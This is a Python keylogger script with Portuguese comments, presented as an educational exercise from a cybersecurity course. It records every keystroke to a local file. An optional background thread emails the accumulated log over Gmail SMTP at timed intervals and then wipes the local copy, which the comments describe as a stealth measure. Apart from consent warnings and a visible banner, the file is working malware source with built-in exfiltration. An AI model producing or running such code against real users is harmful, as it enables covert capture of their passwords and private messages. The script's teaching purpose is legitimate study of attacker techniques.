"""
keylogger_simulado.py
======================
SIMULAÇÃO EDUCACIONAL DE KEYLOGGER — AMBIENTE CONTROLADO

⚠️  AVISO: Este script é EXCLUSIVAMENTE para fins educacionais.
    Execute SOMENTE com seu próprio consentimento, em ambiente controlado.
    Instalar keyloggers em sistemas sem autorização é crime.

Autor: Projeto DIO — Cibersegurança
Descrição:
    Demonstra o funcionamento de um keylogger:
    - Captura teclas pressionadas
    - Salva em arquivo de log com timestamp
    - Exibe técnicas de furtividade (thread em background)
    - Envio opcional por e-mail via SMTP

Dependências:
    pip install pynput

Parar a captura: pressione a tecla ESC
"""

import os
import threading
import smtplib
import platform
from pathlib import Path
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

try:
    from pynput import keyboard
    PYNPUT_DISPONIVEL = True
except ImportError:
    PYNPUT_DISPONIVEL = False
    print("[!] pynput não encontrado. Instale com: pip install pynput")
    print("    Modo de demonstração ativo (sem captura real).\n")

# ─────────────────────────────────────────────
# CONFIGURAÇÕES
# ─────────────────────────────────────────────

ARQUIVO_LOG       = Path("log_teclas.txt")
INTERVALO_EMAIL   = 60        # Segundos entre envios de e-mail (0 = desabilita)
LIMITE_BUFFER     = 50        # Teclas acumuladas antes de salvar no arquivo

# Configurações de e-mail (preencha para testar envio)
# ⚠️ Use uma conta de teste — NUNCA suas credenciais reais em código!
EMAIL_CONFIG = {
    "ativo":     False,                    # Mude para True para ativar envio
    "remetente": "teste@gmail.com",        # Conta remetente (sua conta de teste)
    "senha":     "senha_de_app_aqui",      # Senha de app do Gmail
    "destinatario": "destino@gmail.com",   # Para onde enviar o log
    "smtp_host": "smtp.gmail.com",
    "smtp_port": 587,
}

# ─────────────────────────────────────────────
# ESTADO GLOBAL DO KEYLOGGER
# ─────────────────────────────────────────────

class EstadoKeylogger:
    """Armazena o estado compartilhado entre threads."""
    def __init__(self):
        self.buffer: list[str] = []
        self.total_teclas: int = 0
        self.ativo: bool = False
        self.lock = threading.Lock()
        self.inicio: datetime = datetime.now()

estado = EstadoKeylogger()

# ─────────────────────────────────────────────
# FUNÇÕES DE LOG
# ─────────────────────────────────────────────

def formatar_tecla(tecla) -> str:
    """Converte o objeto tecla em string legível."""
    try:
        # Tecla alfanumérica normal
        return tecla.char
    except AttributeError:
        # Tecla especial (Enter, Space, Backspace, etc.)
        mapa_especiais = {
            "Key.space":     " ",
            "Key.enter":     "\n[ENTER]\n",
            "Key.backspace": "[←]",
            "Key.tab":       "[TAB]",
            "Key.shift":     "[SHIFT]",
            "Key.ctrl_l":    "[CTRL]",
            "Key.ctrl_r":    "[CTRL]",
            "Key.alt_l":     "[ALT]",
            "Key.alt_r":     "[ALT]",
            "Key.caps_lock": "[CAPS]",
            "Key.delete":    "[DEL]",
            "Key.esc":       "[ESC]",
            "Key.up":        "[↑]",
            "Key.down":      "[↓]",
            "Key.left":      "[←]",
            "Key.right":     "[→]",
        }
        return mapa_especiais.get(str(tecla), f"[{str(tecla)}]")


def salvar_buffer():
    """Descarrega o buffer no arquivo de log."""
    with estado.lock:
        if not estado.buffer:
            return
        conteudo = "".join(estado.buffer)
        estado.buffer.clear()

    with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
        f.write(conteudo)


def inicializar_log():
    """Cria o arquivo de log com cabeçalho de sessão."""
    timestamp = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
    sistema = platform.system()
    versao_python = platform.python_version()

    cabecalho = f"""
{'='*60}
  KEYLOGGER SIMULADO — INÍCIO DE SESSÃO
  [PROJETO EDUCACIONAL DIO — APENAS PARA ESTUDOS]
{'='*60}
  Data/Hora: {timestamp}
  Sistema:   {sistema}
  Python:    {versao_python}
{'='*60}
"""
    with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
        f.write(cabecalho)


# ─────────────────────────────────────────────
# ENVIO DE E-MAIL
# ─────────────────────────────────────────────

def enviar_log_por_email():
    """
    Envia o conteúdo do log por e-mail.
    
    Técnica utilizada por keyloggers reais para exfiltrar dados
    sem precisar de acesso físico ao computador da vítima.
    
    Contramedida: Firewalls que bloqueiam SMTP não autorizado,
                  DLP (Data Loss Prevention), análise de tráfego.
    """
    if not EMAIL_CONFIG["ativo"]:
        return

    if not ARQUIVO_LOG.exists():
        return

    with open(ARQUIVO_LOG, "r", encoding="utf-8") as f:
        conteudo_log = f.read()

    if not conteudo_log.strip():
        return

    try:
        msg = MIMEMultipart()
        msg["From"]    = EMAIL_CONFIG["remetente"]
        msg["To"]      = EMAIL_CONFIG["destinatario"]
        msg["Subject"] = f"[Keylogger-Sim] Log — {datetime.now().strftime('%d/%m/%Y %H:%M')}"

        corpo = f"""
SIMULAÇÃO EDUCACIONAL — LOG DE TECLAS
======================================
Sistema: {platform.system()} {platform.release()}
Período: {estado.inicio.strftime('%H:%M:%S')} → {datetime.now().strftime('%H:%M:%S')}
Total de teclas: {estado.total_teclas}

CONTEÚDO DO LOG:
{'-'*40}
{conteudo_log}
"""
        msg.attach(MIMEText(corpo, "plain", "utf-8"))

        with smtplib.SMTP(EMAIL_CONFIG["smtp_host"], EMAIL_CONFIG["smtp_port"]) as servidor:
            servidor.ehlo()
            servidor.starttls()
            servidor.login(EMAIL_CONFIG["remetente"], EMAIL_CONFIG["senha"])
            servidor.sendmail(
                EMAIL_CONFIG["remetente"],
                EMAIL_CONFIG["destinatario"],
                msg.as_string()
            )

        print(f"[✓] Log enviado para {EMAIL_CONFIG['destinatario']}")

        # Limpa o log após envio (torna o keylogger mais furtivo)
        with open(ARQUIVO_LOG, "w") as f:
            f.write("")

    except Exception as e:
        print(f"[✗] Erro ao enviar e-mail: {e}")


def thread_envio_email():
    """
    Thread que envia o log periodicamente por e-mail.
    
    Demonstra como malwares usam timers para exfiltrar dados
    em intervalos regulares, evitando picos suspeitos de tráfego.
    """
    while estado.ativo:
        enviar_log_por_email()
        # Aguarda o intervalo configurado
        timer = threading.Event()
        timer.wait(timeout=INTERVALO_EMAIL)


# ─────────────────────────────────────────────
# CALLBACKS DO TECLADO
# ─────────────────────────────────────────────

def ao_pressionar(tecla):
    """Chamada toda vez que uma tecla é pressionada."""
    if not estado.ativo:
        return

    tecla_str = formatar_tecla(tecla)

    with estado.lock:
        estado.buffer.append(tecla_str)
        estado.total_teclas += 1
        tamanho_buffer = len(estado.buffer)

    # Salva no arquivo quando o buffer está cheio
    if tamanho_buffer >= LIMITE_BUFFER:
        salvar_buffer()


def ao_soltar(tecla):
    """
    Chamada quando uma tecla é solta.
    Keyloggers avançados monitoram a duração das teclas (keystroke dynamics)
    para identificar usuários pelo padrão de digitação.
    """
    # Para a captura quando ESC é pressionado
    if tecla == keyboard.Key.esc:
        return False  # Sinaliza para o listener parar


# ─────────────────────────────────────────────
# PONTO DE ENTRADA
# ─────────────────────────────────────────────

def exibir_banner():
    print("""
╔══════════════════════════════════════════════════════════════╗
║          ⌨️   KEYLOGGER SIMULADO — MODO EDUCACIONAL   ⌨️     ║
╠══════════════════════════════════════════════════════════════╣
║  Este é um projeto EDUCACIONAL da DIO sobre cibersegurança.  ║
║  Monitora APENAS seu próprio teclado, com seu consentimento. ║
║                                                              ║
║  Pressione ESC para encerrar a captura.                      ║
╚══════════════════════════════════════════════════════════════╝
""")


def main():
    exibir_banner()

    # Inicializa o log
    inicializar_log()
    estado.ativo = True

    print(f"[✓] Log sendo salvo em: {ARQUIVO_LOG.resolve()}")
    print(f"[✓] Buffer: {LIMITE_BUFFER} teclas por gravação")
    print(f"[✓] E-mail: {'Ativo' if EMAIL_CONFIG['ativo'] else 'Desativado'}")

    if EMAIL_CONFIG["ativo"] and INTERVALO_EMAIL > 0:
        t_email = threading.Thread(target=thread_envio_email, daemon=True)
        t_email.start()
        print(f"[✓] Thread de e-mail iniciada (intervalo: {INTERVALO_EMAIL}s)")

    print("\n[→] Captura iniciada. Pressione ESC para parar...\n")

    if not PYNPUT_DISPONIVEL:
        print("[!] pynput não instalado. Demonstração sem captura real.")
        print("    Instale com: pip install pynput")
        print("    e execute novamente.\n")
        return

    # Inicia o listener de teclado
    # Nota: o listener bloqueia até ao_soltar retornar False (tecla ESC)
    with keyboard.Listener(
        on_press=ao_pressionar,
        on_release=ao_soltar,
        suppress=False   # False = não bloqueia as teclas para outros programas
    ) as listener:
        listener.join()

    # Encerramento
    estado.ativo = False
    salvar_buffer()  # Salva o que ficou no buffer

    # Adiciona rodapé de sessão ao log
    duracao = datetime.now() - estado.inicio
    with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
        f.write(f"""

{'='*60}
  FIM DE SESSÃO
  Duração: {str(duracao).split('.')[0]}
  Total de teclas registradas: {estado.total_teclas}
{'='*60}
""")

    # Envio final do log
    if EMAIL_CONFIG["ativo"]:
        enviar_log_por_email()

    print(f"\n[✓] Captura encerrada.")
    print(f"[✓] Total de teclas registradas: {estado.total_teclas}")
    print(f"[✓] Log salvo em: {ARQUIVO_LOG}")
    print("\n⚠️  Lembre-se: este é um exercício educacional.\n")


if __name__ == "__main__":
    main()
